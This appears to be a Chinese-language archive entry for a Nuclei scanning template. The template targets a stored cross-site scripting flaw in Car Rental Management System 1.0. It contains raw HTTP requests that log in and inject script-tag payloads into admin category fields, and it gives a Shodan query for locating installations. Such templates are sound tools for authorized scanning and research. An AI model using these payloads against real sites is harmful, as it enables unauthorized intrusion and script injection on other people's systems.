---
title: 'carrental-xss: Car Rental Management System 1.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: car_rental_management_system_project
product: Car Rental Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/carrental-xss.yaml
biupoc_url: https://poc.biu.life/ti/tuKVQE0iQ6eqHhdqQ5HGs18oXb4hnKVSa4nF5ZQdBLxI7wcWFInkN9QpKY-0XqrUPJlfKML4kCZpMPC1In5L0MSF_RAQxMz9j9P-rUgOWQH2VMS2VsmxXzc
references:
- https://www.exploit-db.com/exploits/49546
- https://scanrepeat.com/vulnerability-database/car-rental-management-system-cross-site-scripting
- https://vuldb.com/?submit.469216
- https://vuldb.com/?submit.624187
---

# carrental-xss: Car Rental Management System 1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tuKVQE0iQ6eqHhdqQ5HGs18oXb4hnKVSa4nF5ZQdBLxI7wcWFInkN9QpKY-0XqrUPJlfKML4kCZpMPC1In5L0MSF_RAQxMz9j9P-rUgOWQH2VMS2VsmxXzc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Car Rental Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Car Rental Management System 1.0 contains a cross-site scripting vulnerability via admin/ajax.php?action=save_category in Name and Description parameter.

## PoC

```yaml
id: carrental-xss

info:
  name: Car Rental Management System 1.0 - Cross-Site Scripting
  author: arafatansari
  severity: medium
  description: |
    Car Rental Management System 1.0 contains a cross-site scripting vulnerability via admin/ajax.php?action=save_category in Name and Description parameter.
  reference:
    - https://www.exploit-db.com/exploits/49546
    - https://www.sourcecodester.com/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:car_rental_management_system_project:car_rental_management_system:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    shodan-query: http.html:"Car Rental Management System"
    product: car_rental_management_system
    vendor: car_rental_management_system_project
  tags: xss,cms,authenticated,edb,intrusive,vuln

http:
  - raw:
      - |
        POST /admin/ajax.php?action=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}
      - |
        POST /admin/ajax.php?action=save_category HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryCMJ5bh3B6m9767Em

        ------WebKitFormBoundaryCMJ5bh3B6m9767Em
        Content-Disposition: form-data; name="id"

        ------WebKitFormBoundaryCMJ5bh3B6m9767Em
        Content-Disposition: form-data; name="name"

        </script><script>alert(document.domain)</script>
        ------WebKitFormBoundaryCMJ5bh3B6m9767Em
        Content-Disposition: form-data; name="description"

        <script>alert(document.domain)</script>
        ------WebKitFormBoundaryCMJ5bh3B6m9767Em--
      - |
        GET /admin/index.php?page=categories HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<p>Name: <b></script><script>alert(document.domain)</script></b>'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ddb97f668714983144b070d85db8ef0195ad6f3456d20db7fe348a0e98813a22022029d5c7231f90a5bc1566e791bc98371481ed15b31dcf9741b3af0b0c7e4d79a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_carrental-xss-car-rental-management-system-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_carrental-xss-car-rental-management-system-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/carrental-xss.yaml
- https://www.exploit-db.com/exploits/49546
- https://scanrepeat.com/vulnerability-database/car-rental-management-system-cross-site-scripting
- https://vuldb.com/?submit.469216
- https://vuldb.com/?submit.624187
